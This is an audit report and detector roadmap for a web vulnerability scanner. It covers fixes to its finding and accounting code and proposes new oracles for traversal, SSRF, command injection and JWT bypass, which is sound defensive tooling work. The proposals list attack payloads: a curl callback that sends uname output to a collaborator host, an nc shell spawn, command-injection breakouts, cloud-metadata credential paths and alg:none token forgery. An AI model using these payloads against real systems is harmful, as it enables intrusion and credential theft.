# Janissary — Audit Findings & Fix Proposals (verified)

**Tree:** `HEAD 42103e0`
**Scope:** `engine/scanner.py`, `verification/*`, `detection/analyzer.py`, `detection/pathtraver_echo_empty_oracle.py`, `harness/pathtraver.py`, `heuristic/provider.py`, ADR-036.
**Method:** source-read audit, now machine-verified end-to-end by `janissary-audit.ps1` (one read-only pass, 12 DETECTED / 4 INFO on `42103e0`). Every finding below is **Verified** from source unless marked otherwise.

Nothing in the repo was changed. Each proposal (P1–P5) is independently authorizable; none is bundled.

---

## 1. Executive summary

The scanner's detection gates are sound. Its **evidence-and-emission chain is not** — it crashes on one path, miscounts on two, and silently discards proof on four. The single highest-severity item: on an authenticated endpoint (4xx baseline that returns ≥500 under a payload) the analyzer emits a `status_change`, the engine correctly marks it `unproven`, and the emit site pushes it into the verified-only `findings` list — tripping an invariant assertion that aborts the scan for that target. In a batch run the CLI's broad `except Exception` swallows it, so the run **exits reporting success with the auth-gated target silently absent from all output**.

| Pri | Finding | Status | Proposal |
|---|---|---|---|
| **P1** | Unproven `status_change` → verified-only `findings` → `AssertionError`; batch handler swallows it → silent target loss | **Verified** | P1 — emit() router |
| **P2** | ADR-036: `requests_measured` counted on two no-response paths (`:2577`, `:3294`) | **Verified** | P2 — ADR-036 amendment |
| **P3** | Status writers swallow all failures; 2 tautological flags; one `sort_keys` gap | **Verified** | P3 — status integrity |
| **P4** | `parse_evidence` not in `_EVIDENCE_FIELDS` → dropped at `_promote` (latent; bypass set empty) | **Verified** | P4 — evidence retention |
| **P5** | Traversal evidence provenance: recording opt-in & unresolvable; burned observation IDs; **critical** oracle evidence discarded | **Verified** | P5 — evidence channel |

Theme for whoever authorizes: **this class doesn't need detecting better, it needs proving better.**

---

## 2. Verified findings register

| # | Claim | Evidence | Status |
|---|---|---|---|
| P1.1 | `record()` appends to `findings` with no status routing | scanner.py 850–861 | Verified |
| P1.2 | `_validate` raises on engine-emitted, non-verified findings | 660–675 | Verified (invariant) |
| P1.3 | `status_change` emitted severity `high` on `base!=0` + `status>=500` → clears the `:3061` info-skip | analyzer.py 718–736 | Verified |
| P1.4 | Corroborator (#2) precedes AnalyzerImplicit (#9) → `status_change` marked `unproven` | scanner.py 625–636; confirmers.py | Verified |
| P1.5 | 12 unguarded `record()` call sites (vs 4 that route) | proximity scan | Verified |
| P1.6 | cli.py:732 `scanner.scan()` wrapped by `except Exception` (:733) → silent drop | cli.py 732–733 | Verified |
| P1.7 | No `except AssertionError` anywhere in src | grep | Verified |
| P2.1 | `preflight()` is bare `(bool,str)`; `:2577` counts no-response failures MEASURED | 1597–1615, 2574–2577 | Verified |
| P2.2 | `:3294` increments `requests_measured` above the `if r2 is not None` guard | 3289–3295 | Verified |
| P3.1 | Status writers `except Exception: pass` (6 in scanner.py) | 2465–2563 | Verified |
| P3.2 | 2 hardcoded `recording_enabled: True`; `_write_recording_status` omits `sort_keys` | 2525–2560 | Verified |
| P4.1 | `parse_evidence` absent from the 26-field `_EVIDENCE_FIELDS`; `_promote` copies only those | engine.py 36–82 | Verified |
| P5.1 | `_maybe_record_observation` opt-in (`recorder is None` → return) + `suppress(Exception)`; IDs copied (engine.py 58–61) but no confirmer resolves them | scanner.py 2236–2261 | Verified |
| P5.2 | Recorder assigns `observation_id` **before** the write `try:` → burned ID on failure (failure *is* counted in diagnostics) | pathtraver.py 164–185 | Verified (corrected) |
| P5.3 | `finding_for` emits `"evidence"`; no candidate field / `_EVIDENCE_FIELDS` entry copies it → a **critical** existence-oracle finding ships with its proof discarded | pathtraver_echo_empty_oracle.py 134–145 | Verified |
| P5.4 | `observation_id` is a deliberate *probe* identity (excludes body/status/timestamp) | provider.py 59–83 | INFO — posture, not a defect |

Why the suite stays green over P1: `test_cli_unproven_display.py` models the fixture on the literal `401 → 500` crash case but hand-routes it to `candidates` and never calls `record()`.

---

## 3. P1 - Unproven-routing fix (SHIPPED)

**Status: fixed** on branch `audit/emission-chain-findings` (commit 0a7c3ef); full suite green (2196 passed, 3 skipped).

### Fix - add `ScanSummary.emit()`; keep `record()` strict

`record()` is deliberately a strict verified-only gate: `test_scan_invariant::test_scan_summary_record_rejects_unproven` requires it to raise on an unproven finding. So routing does NOT go inside `record()` - it goes in a new emission entry point, and the one site that emits an unproven `status_change` is pointed at it.

```python
def emit(self, finding) -> bool:
    """Route a finding by verification_status (single emission entry)."""
    if getattr(finding, "verification_status", "verified") != "verified":
        self.candidates.append(finding)  # _CandidatesList enforces == "unproven"
        return False
    return self.record(finding)  # strict verified-only gate, unchanged
```

The analyzer differential emit site changes `summary.record(finding)` -> `summary.emit(finding)`. `record()` is untouched and stays the loud invariant backstop.

### Why this, not centralizing in `record()`

The first attempt centralized routing inside `record()`, making it silently absorb unproven findings - that broke `test_scan_invariant` (the strict gate is intentional). Keeping `record()` strict and adding `emit()` preserves the invariant and fixes the crash. The other `summary.record(` sites emit verified findings, so they keep calling `record()`; only the analyzer `status_change` path needed routing - matching the four pre-existing guarded sites.

### Tests

`tests/unit/test_record_routing.py`: `emit()` routes unproven -> candidates and verified -> findings; `record()` still raises on unproven.

### Scope note

This routes the one site that currently emits unproven. The other unguarded `record()` callers emit verified findings today and are safe; if a future change makes one emit unproven, `record()`'s raise is the loud backstop that catches it - by design.

## 4. P2 — ADR-036 accounting amendment

**Status: SHIPPED.** `:3294` noexist probe in PR #9; `:2577` preflight (all three phase call-sites) in PR #10. The four sibling dispatch-counting sites (header sink, public asset, template probe, computed pair) are brought into §3 compliance in P2c (section 8). The spec below records what shipped.

ADR-036 is Accepted and implemented; two sites violated its §Decision 1 / §3 ("one-to-one with an observed response").

**`:3294` (clean one-liner).** The increment sits above the guard:

```python
except requests.RequestException:
    r2 = None
# D-7 audit: MEASURED — one per traversal noexist probe request
summary.requests_measured += 1        # <- counts even when r2 is None
if r2 is not None:
    snap2 = ResponseSnapshot.from_response(...)
```

Fix — move it inside the guard (the response-observed signal is already in scope):

```python
    r2 = None
if r2 is not None:
    # D-7 audit: MEASURED — one observed response per traversal noexist probe
    summary.requests_measured += 1
    snap2 = ResponseSnapshot.from_response(...)
```

**`:2577` (signature change).** `preflight()` returns `(bool, str)`, so the caller can't tell a no-response failure (RequestException / `r is None`) from a response failure (status≥500 / empty body). Change it to carry the signal:

```python
def preflight(self) -> tuple[bool, str, bool]:        # (ok, reason, response_observed)
    ...
    except requests.RequestException as e: return False, f"request error: {e}", False
    if r is None:                          return False, "no response", False
    if r.status_code >= 500:               return False, f"server error: HTTP {r.status_code}", True
    if not (r.text or "").strip():         return False, "empty body", True
    return True, "", True
```

Caller at `:2575–2577`:

```python
ok, reason, observed = self.preflight()
if observed:
    summary.requests_measured += 1
```

Update both inline `# D-7 audit: MEASURED` comments. This is an **amendment to ADR-036**, recording the no-response paths as non-measured and preserving the two response paths as MEASURED.

### Gate
`M89 delta 0`; the ADR-036 provenance tests pass; a failed-preflight / failed-noexist-probe scan excludes the unobserved attempt from `requests_measured`.

---

## 5. P3 — Status-writer integrity

The four `_write_*` methods (2465–2562) are `try: … except Exception: pass` ("Never raises"). Subsystems self-account honestly (payloads carry `records_attempted`/`records_written`/`failures_total`), so this is a **trust/observability** gap, not corruption:

- A failed status-file write vanishes silently; a missing file is ambiguous (not-configured vs off vs failed-write).
- `recording_enabled: True` / `recorder_constructed: True` are hardcoded (2525–2526, 2550–2551) — they can only ever be `True` (early return when the recorder is `None`). Drop or compute them.
- `_write_recording_status` omits `sort_keys=True` (2560) — nondeterministic output.

### Fix
Emit a sentinel / log on write failure instead of `pass`; remove the tautological flags; add `sort_keys=True`. Compounds P1 (a crash already loses these files, doubly hiding an incomplete scan).

---

## 6. P4 — `parse_evidence` retention

`_EVIDENCE_FIELDS` is a 26-name tuple (engine.py 36–63) and `_promote` copies **only** those (`evidence = {name: source[name] for name in _EVIDENCE_FIELDS}`, :73). `parse_evidence` isn't in it, so the field the `BypassParseProofConfirmer` gate decides on (`has_parse_evidence(candidate)`) never reaches the emitted `ScanFinding`. Latent only because `BYPASS_PAYLOAD_NAMES` is empty; populate it and the verdict's evidence dies at the engine boundary.

### Fix
Add `parse_evidence` to `_EVIDENCE_FIELDS` (and to `_to_scan_finding`'s copy list) so the bypass gate's input survives to the finding.

---

## 7. P5 — Path-traversal evidence channel

The gates are fine; the proof channel is thin. Three verified defects and one posture note.

- **P5.1 — provenance (Verified).** `_maybe_record_observation` returns early when `self._recorder is None` (recorder set only with `--record-case-dir`) and wraps the call in `contextlib.suppress(Exception)`. Findings copy `first/last/contributing_observation_id` (engine.py 58–61), but in a normal scan nothing records those observations, and no confirmer resolves an ID — so the IDs are unresolvable labels.
- **P5.2 — burned IDs (Verified, corrected).** The recorder assigns `observation_id` and bumps `_observation_counter` *before* the write `try:` (pathtraver.py 164–168); a failed write burns an ID and makes the sequence non-contiguous. **Correction to the earlier pass:** this is *not* silent — the `except` increments `failures_total` and calls `_record_failure_safe`, so the failure is accounted. The defect is only the burned/non-contiguous ID.
- **P5.3 — discarded proof (Verified).** `finding_for` returns `{"type": "pathtraver_existence_oracle", "severity": "critical", …, "evidence": EVIDENCE_PREFIX + payload_exists}` (134–145), but no candidate field reads `f.get("evidence")` and `_EVIDENCE_FIELDS` has no plain `evidence` entry. So a **critical-severity** existence-oracle finding ships with its proof string discarded.
- **P5.4 — probe identity (INFO, not a defect).** `_compute_observation_id`'s docstring states it is deliberately a *probe* identity, excluding body/status/timestamp for cross-replay stability, with the acknowledged consequence that same-probe/different-response observations share an ID. A documented tradeoff, not a bug.

### Fix (dependency order)
1. **Product decision first:** does traversal ship as existence/execution-only, or claim content proof? The oracles carry status/length, not disclosure — the ceiling, not the plumbing.
2. Carry the decisive observation + its same-branch baseline on the candidate (P5.3), and decouple recording from `--record-case-dir` (P5.1) so a normal scan has resolvable provenance.
3. A real confirmer for the traversal types, with an existence check on any referenced observation.
4. Move the `observation_id` assignment inside the `try:` (P5.2).

---

## 8. Strategic roadmap (order of work)

P1 is shipped (PR #8); P2 (noexist) shipped (PR #9). Remaining work is ordered deliberately: cheap confirmed-defect fixes first (no product decisions, low risk), then the evidence-proof investment that is this audit's central theme ("prove better, not detect better"), then adjacent-class hardening. P = audit defect; E = research-informed enhancement (section 9). Each item is its own branch/PR; none is bundled.

Group 1 - close the confirmed defects (small, isolated, no decisions):
  1. P2  ADR-036 accounting                                [SHIPPED]
         - noexist probe (:3294)                           PR #9
         - preflight (:2577 + all three phase call-sites)  PR #10
           ADR-036 §3 governs (measured = observed response); preflight returns
           (ok, reason, observed) and counts only when observed; recon test corrected
           (RequestException -> 0).
         - P2c (SHIPPED): the four sibling sites now count on observed response, not
           dispatch — header sink (gated on `r is not None`), public asset (`counted`
           gated on a non-None `_origin_fetch`), template probe and computed pair
           (increment moved past the exception/None guards). Six regression tests added
           (one per failure path, plus the template no-reply branch).
  2. P3  status-writer integrity (swallow / tautological flags / sort_keys)
  3. P4  parse_evidence into _EVIDENCE_FIELDS               (latent; trivial; prevents a future silent drop)

Group 2 - the evidence-proof investment (the traversal cluster):
  4. E4  blind-write traversal oracle + /proc real-FS proof + DNS-restricted OOB bypass   [KEYSTONE]
         also closes the P5.1 DNS-only-OOB provenance gap
  5. P5  traversal evidence channel: route status/length to candidates, integrate E4's
         oracle, and make the existence-vs-content-proof product call (E4 makes existence provable)
  6. E1  Unicode-normalization traversal payloads           (bundle into the traversal detector)
  7. E3  traversal in URL host/path for fetch-to-disk sinks (needs E4's write oracle to confirm)

Group 3 - adjacent-class hardening:
  8. E5  SSRF: metadata + private-range oracle, redirect-following, DNS-rebinding pin
  9. E2  command-injection: breakout payloads, OOB confirmer on the collaborator,
         timing-only treated as unproven (corroborator)
 10. E6  JWT trust-boundary oracle: alg:none / signature-stripped acceptance as a confirmer;
         extends trustbound_oracle; flow-stateful (harvest nonce -> replay forged token). New
         vuln class (auth bypass) - promote ahead of Group 3 only if the active CVE family warrants.

Deferred:
  -  CSPT (client-side path traversal) - requires DOM/browser analysis; outside the current
     server-side request/response engine. Revisit with a DAST capability.

Why this order:
- E4 leads the traversal cluster because it is the proof channel the whole P5 class was
  blocked on, and it independently fixes the DNS-restricted OOB gap (P5.1). Everything else
  in Group 2 builds on it (E3) or integrates with it (P5, E1).
- Group 1 ships first: cheap, decision-free, and it closes the audit's confirmed-defect list
  before the larger capability work starts.

Per-PR hygiene: apply via the item's guarded script, run the full suite (the pre-push hook
gates it), commit scoped, and re-run janissary-audit.ps1 to watch the relevant row flip.
The audit tool tracks defects (P-items); E-items are new capabilities and carry no
DETECTED/CLEARED row until built - they are tracked here, in this roadmap.

## 9. Research-informed enhancements (E1-E8)

From an external security-research review (Dec 2026). New detection/verification capabilities,
not defects in the current tree.

### E4 - Write-sink traversal: discovery + write/existence oracle + real-FS proof + DNS-restricted OOB   [keystone, PROPOSED]

Source: "Escalating a Blind Upload to RCE via Path Traversal into Cron and DNS-Restricted
Callback Bypass" (infosecwriteups).

Baseline and gap. Traversal confirmation today is entirely read-based (check_pathtraver_oracle
existence probe, the depth-invariant convergence oracle, the notfound / static-asset /
echo-empty oracles, the reflection guard). There is no write-sink discovery or confirmation
channel. E4 adds that channel - the content-proof investment P5 (section 7) was waiting on.

Status: PROPOSED, queued behind the current operation. Discovery and each oracle land as
separate PRs in dependency order; none is authorized for code until this section is reviewed.
Decision record: ADR-060 (Proposed), which adopts this section's E4a-E4d lettering and M75
mapping and adds the review refinements folded into E4a/E4b below.

Governance invariant: discovery never emits a verified finding by itself. E4a produces only
unproven candidates. Promotion happens only via E4b/E4c/E4d under the mapping below, and only
after that step's mandatory negative controls pass.

E4a - Sink discovery.
- First slice, single source: OpenAPI 3.0 request bodies janissary already ingests - import
  multipart/form-data fields of type string / format binary as upload-input candidates. Candidate
  metadata preserves the distinction that a multipart binary field establishes an upload *input*,
  not necessarily a caller-controlled server-side *destination* (upload-input is strictly weaker
  than destination-bearing).
- Separately scoped later slices (not E4a, and not silent expansions of it): HTML multipart
  <form> file-input discovery; and destination-name recognition for path / dir / destination /
  filename parameters, which are weak evidence and get their own recognition rules and tests.
- Probe traversal forms on confirmed candidates (relative, URL-encoded ..%2f, leading slash, and
  the E1/E3 encodings) - not just query params.
- Output: CandidateFinding(s) only; no exploitability claim.
- Acceptance: new sinks emitted as unproven candidates on a fixture app; no verified finding
  from discovery alone; existing param probing unchanged. Negative: a non-multipart body, a
  multipart body with no binary field, and a JSON body emit no upload-input candidate.

E4b - Write/existence oracle (requires E4a).
- Endpoint-semantics precondition: the oracle fires only where there is evidence the endpoint
  actually exercises the relevant destination-creation operation. It MUST NOT infer filesystem
  existence from generic HTTP success/failure - handlers that overwrite, normalize, reject, or
  silently redirect destinations do not exhibit the asymmetry and are excluded. An upload-input
  candidate is promoted to destination-bearing only on evidence tying the response to a stored
  upload/destination path; a 201 or a Location header alone is not filesystem-destination proof.
- Oracle: where the precondition holds, a destination resolving onto an existing non-directory
  object fails creation (error / no URL) while an absent destination succeeds (URL returned);
  that asymmetry makes the write endpoint a file-existence oracle - the same differential shape
  as check_pathtraver_oracle, keyed on write-success vs write-failure.
- Mandatory negative controls (all required before promotion): baseline write, existing-object
  control, absent-object control, nonce-suffixed control, and repeatability. Only the asymmetry
  across controls fires the oracle; never a single response.
- Acceptance: on a fixture app with a dir-creating handler, the oracle verifies the asymmetry
  with all controls passing; on overwrite/normalize/reject/redirect handlers it abstains; the
  result is repeatable.

E4c - Real-filesystem discrimination (requires E4b).
- Corrected standard: the distinction to prove is real-filesystem write vs application-level
  storage, NOT writable-vs-unwritable path classes. /proc-vs-/tmp,/etc,/root is rejected as a
  discriminator: /tmp being writable does not prove a host (vs container or app-managed)
  filesystem, and /etc,/root behavior depends on process identity, permissions, capabilities,
  mount namespace, and container configuration. A /root write does not prove a root backend.
- Proof method: a controlled, disposable filesystem fixture with an independently observable
  result (out-of-band observation of the written artifact on the real filesystem), so the
  real-FS claim rests on an independent signal, not a path-class heuristic.
- Privileged-path fingerprinting is kept OUT of the default confirmation path.
- Acceptance: a real-FS write is confirmed only via the independent fixture observation;
  removing that observation downgrades to unproven; no privileged-path inference in the default
  path.

E4d - DNS-restricted OOB bypass (separate collaborator integration + provenance review; largely
independent of E4b/E4c).
- When external DNS egress is blocked but IP egress is not, confirm via an IP-pinned callback
  (curl --resolve host:port:IP, or a Host header to a fixed IP) instead of a DNS-resolved
  hostname. Also closes the P5.1 DNS-only-OOB provenance gap.
- Promotion is governed by the existing OOB verification contract; provenance is reviewed
  before this lands.
- Acceptance: an IP-pinned callback confirms OOB where DNS egress is blocked, under the existing
  OOB provenance rules; no verified path outside that contract.

M75 verification mapping (separates proving endpoint behavior from proving security impact):

| Evidence | Classification |
|---|---|
| Sink discovered, no confirmation | candidate / unproven |
| Repeatable write/existence asymmetry with valid controls | verified write/existence behavior |
| Independently established real-filesystem write | verified real-FS traversal |
| Successful write without real-FS or OOB proof | candidate / unproven |
| DNS-restricted OOB callback with validated provenance | verified, only under the existing OOB verification contract |

Dependency order: E4a -> E4b -> E4c (the stronger filesystem claim is attempted only after E4b
demonstrates a reliable write primitive); E4d lands last. Net: E4 is the content-proof channel
P5 (section 7) was waiting on - a write/existence oracle plus an independently-verified real-FS
discriminator.

### E1 - Unicode-normalization traversal payloads
Source: YesWeHack, PyPI sanitize-filename.
Sanitizers that blacklist ASCII separators BEFORE Unicode (NFKD/NFKC) normalization are
bypassable with compatibility characters: U+FF0F (fullwidth solidus) survives the filter and
normalizes to "/", yielding /../../../etc/passwd. Add a compatibility-separator payload family
(code points that decompose to / \ .). Check: join the sanitized value to a base dir, normalize,
confirm it stays inside; an absolute or outside-base result confirms.

### E3 - Traversal in URL host/path for fetch-to-disk sinks
Source: WP Rocket CVE-2026-125812.
A server that fetches a URL and writes it to a cache/output path by concatenating the parsed
host and path without resolving dot-dot: http://../x (dot-dot in the host component) and
http://host/a/../../../file (dot-dot in the path) escape the root. Add both to any
server-fetched-URL parameter. Confirmation is blind-write -> use E4's oracle.

### E5 - SSRF via server-side renderers: cloud-native metadata oracle + redirect-following
Source: Shopify SSRF (HackerOne #341876); 2026 cloud-metadata SSRF reporting (IMDSv2,
GCP/Azure metadata, Kubernetes).
Any server-side browser / screenshot / URL-preview / web-to-PDF / link-unfurl / file-fetch
feature is an SSRF primitive. The 2026 payoff is cloud credentials, so the first-class oracle
targets are the metadata services, not legacy IP-notation tricks:
- AWS: 169.254.169.254/latest/meta-data/iam/security-credentials/ ; detect IMDSv1 (direct GET
  returns creds) vs IMDSv2 (session token: PUT /latest/api/token with
  X-aws-ec2-metadata-token-ttl-seconds, then GET with X-aws-ec2-metadata-token). A server that
  completes the IMDSv2 token dance against an attacker-supplied host is the strong signal.
- GCP: metadata.google.internal /computeMetadata/v1/instance/service-accounts/ with the
  required Metadata-Flavor: Google header.
- Azure: 169.254.169.254/metadata/instance with the required Metadata: true header and
  api-version.
- IPv6 / link-local: fd00:ec2::254 (AWS IPv6 metadata), ::1, IPv6 ULA/link-local; plus the
  private ranges (127/8, 10/8, 172.16/12, 192.168/16, 169.254/16).
- Kubernetes: the node metadata endpoint and SSRF-reachable internal targets (kube-apiserver,
  kubelet :10250); prefer detecting access over the node-identity credential path.
Oracle discipline unchanged: validate EVERY request (probe with a redirector that 302s to an
internal/metadata target, reinforcing ssrf_redirect / _oob), resolve all A/AAAA records and pin
DNS (anti-rebinding). Legacy decimal/octal/hex-IP and URL-parser-discrepancy bypasses are
retained as a secondary bypass set, not the headline.

### E2 - Command-injection oracle hardening
Source: YesWeHack, OS command injection guide.
- Breakout payload set:  '; <cmd> #   "; <cmd>; "   $(<cmd>)   `<cmd>`   ||<cmd>||   &<cmd> #
  |<cmd> #   &&   ;
- Timing-only is a corroborator, never verified: if the server responds before the command
  finishes, the symptom is missing data, not a delay.
- OOB confirmer on the existing collaborator: curl "$(uname).<collab>" / nslookup callbacks;
  uname doubles as an OS fingerprint. Space-filter bypass: brace expansion $({nc,-c,sh,...}).

### Deferred - CSPT (client-side path traversal)
Source: mugh33ra (Medium). Redirects which API endpoint the victim's browser calls, built from
unsanitized user data; lives in the browser/DOM. Out of scope for the server-side engine;
revisit if a DAST/browser-analysis capability is added.

### E6 - JWT trust-boundary / unverified-signature oracle (research-informed)

**Summary.** Detect and prove that a target accepts a JWT / `id_token` it never legitimately signed - the `alg:none` / algorithm-not-allow-listed bypass. A confirmed finding is an unauthenticated full-authentication bypass.

**Vulnerability class.** SSO/OIDC integrations that validate a token using the algorithm named in the token's own header, with no server-side allow-list. Active 2026 CVE family:

- CVE-2026-54733 (Moodle local_o365): base64-decodes the JWT payload and authenticates from the `upn` claim without verifying the signature.
- CVE-2026-2628 (WordPress Entra ID / Azure AD SSO plugin): auth bypass from missing id_token validation.
- PT-2026-22830 (Devolutions Server): forged JWT accepted at `/api/v1/login`.
- Reference exploit: Basel Hossam, "Azure AD SSO Bypass: From Forged JWT Token to Full Administrative Access" - `alg:none` id_token forged against an OIDC implicit `/callback`.

**Detection signal / preconditions.** An endpoint consuming a JWT (`id_token`/`jwt` in a POST body, `Authorization: Bearer`, or a cookie), recognizable by structure: three base64url segments, header decoding to `{"alg": ...}`. For the OIDC-callback variant, an initiator step returns `nonce`/`state` (in an authorize redirect) plus a self-referential cookie the backend later checks only against itself.

**Oracle (flow-stateful, 2 steps).**

1. Harvest `nonce` / `state` / cookie from the initiator request.
2. Submit a forged token: header `{"alg":"none"}`, a syntactically valid payload echoing the harvested `nonce`, empty third segment.

Proof: the server mints a session (`Set-Cookie: session=...`) or returns an authenticated 200 for a token no issuer signed -> confirmed signature-not-verified bypass. Self-contained: the app validates against its own nonce; no real IdP interaction and no victim required.

**False-positive floor.** A random token AND a correctly structured token carrying a bad signature under the expected algorithm must both be rejected. Only acceptance of the `alg:none` / signature-stripped forgery fires the oracle (standard differential baseline).

**Verified vs unproven (M75-aligned).**

- `alg:none` / signature-stripped acceptance -> `verified`.
- RS256 -> HS256 algorithm confusion (requires the public key) -> `unproven` candidate.

**Build notes (read before implementing).**

- Extends, does not greenfield: `trustbound_oracle` and `securecookie_oracle` already exist; E6 is most likely an extension of the trust-boundary oracle. Audit both before adding a new confirmer.
- Flow-stateful cost: unlike the single-request confirmers, this is harvest-then-replay across >=2 requests with cookie/nonce carry. That orchestration is the primary engineering cost, not the token forging; resolve it in the design.

**Strategic placement.** E6 is a net-new detector/oracle; slot it in the roadmap after the in-flight traversal track (E4 -> P5 -> E1 -> E3) unless the active CVE family argues for pulling it forward. P2 (noexist accounting) is DONE - PR #9.

**2026 expansion (PayloadsAllTheThings + 2026 CVE review).** Beyond alg:none, the same trust-boundary oracle covers: null-signature acceptance (CVE-2020-28042 - a real alg declared with an empty signature); key-injection via an embedded `jwk` in the header (CVE-2018-0114); `jku` / JWKS header injection pointing at an attacker-hosted key set (OOB-confirmable via the collaborator); and `kid` claim misuse (path-traversal or SQLi through the key-id), which links this oracle to the traversal and SQL confirmers. alg:none / null-sig / key-injection are verified-capable; `jku` and `kid` are OOB- or traversal-confirmable; RS256->HS256 confusion stays unproven without the public key.

#### Traversal track - encoding-gap checklist (Directory-Traversal-Payloads review)

Verify the payload generator emits these raw wire forms (NFKD-normalizing output is not the same as emitting bytes a naive server-side decoder mishandles):

- Overlong UTF-8: `%c0%ae` (.), `%c0%af` (/), `%c1%9c` (\).
- `%u` 16-bit notation: `%uff0e` (fullwidth .), `%u2215` (division slash), `%u2216` (set-minus).
- Confirm double-encoded separators (`%252f`, `%255c`) and `/proc/<pid>/fd/<n>` as a proof target alongside the existing `/proc` real-FS channel.

### E7 - Web cache deception / poisoning oracle (2026, PROPOSED)
Source: 2026 web-cache security research (Golinelli PhD, Feb 2026; Intigriti/Zhero 2026;
CVE-2026-2836, Pingora default cache-key). Noted gap: no automated detection tooling exists.
- Class: an unkeyed request input (e.g. X-Forwarded-Host, X-Forwarded-Scheme, a path/extension
  trick) influences a response the shared cache stores under a key that omits that input
  (RFC 9111 key = method + URI). One crafted request poisons the cached response for its TTL;
  web cache deception instead tricks the cache into storing a private/authenticated response at
  a public key.
- Oracle (differential, cache-aware): send the probe with a distinctive unkeyed input; confirm
  (a) the response reflects the injected value AND (b) a second, clean request to the same cache
  key returns the poisoned value, with X-Cache / Age / CDN cache-status headers showing a HIT on
  the clean request. The clean-request HIT of injected content is the verified signal;
  reflection alone is unproven.
- FP floor: a cache-busting control (unique query) must NOT show the poisoned value; the poisoned
  HIT must be reproducible. Blast radius is controlled (unique probe markers; never poison a
  shared production key beyond the probe path).
- Fit: janissary's verified-oracle model fills the "no tooling" gap; net-new detector, not an
  extension. Full design pass (acceptance criteria, safe-probe blast-radius rules) before
  authorization.

### E8 - HTTP/2-downgrade request smuggling (2026, PROPOSED - major, high-effort)
Source: Kettle, "HTTP/1.1 Must Die: The Desync Endgame" (Black Hat USA 2025 / 2026); CDN-layer
desync affecting Akamai / Cloudflare / Netlify-class infrastructure.
- Class: a front-end speaks HTTP/2 but downgrades to HTTP/1.1 to the back-end, re-introducing
  CL/TE desync and HTTP/2-exclusive variants (0.CL, Expect-based, request tunnelling).
- Detection MUST be timing-based and non-destructive: probe for parser discrepancy via
  self-contained connection-state timing differentials, NEVER a live desync that could affect
  other users' requests. The safety model is the hard part and the gating deliverable.
- Verified/unproven: a reproducible timing discrepancy consistent with a parser desync is at most
  unproven absent a self-contained confirmation; a safe, self-targeted confirmation with no
  cross-user impact is verified.
- Status: highest-impact modern class janissary lacks, but highest-effort and highest-risk;
  design the safety model first, in its own pass, before any code.

### Lower-priority candidates (recorded, not scheduled)
- XXE: declining (modern XML parsers disable external entities by default); still present in
  enterprise / SOAP / XML-API and exotic carriers (SVG/DOCX/XLSX). OOB/error-based oracle fits
  the collaborator, but lower prevalence - revisit on demand.
- NoSQL injection: reuses the SQLi differential/boolean machinery (operator injection, auth
  bypass, blind length/data extraction) - a natural SQLi sibling. Medium value.
- Open redirect: detectable (inject target, observe 3xx Location); synergizes with E5
  redirect-following.
- Deprioritized as legacy (not representative of 2026/2027 infrastructure): null-byte %00
  traversal, overlong UTF-8, IIS short-name, ASP.NET cookieless, and IP-notation-only SSRF
  bypasses.
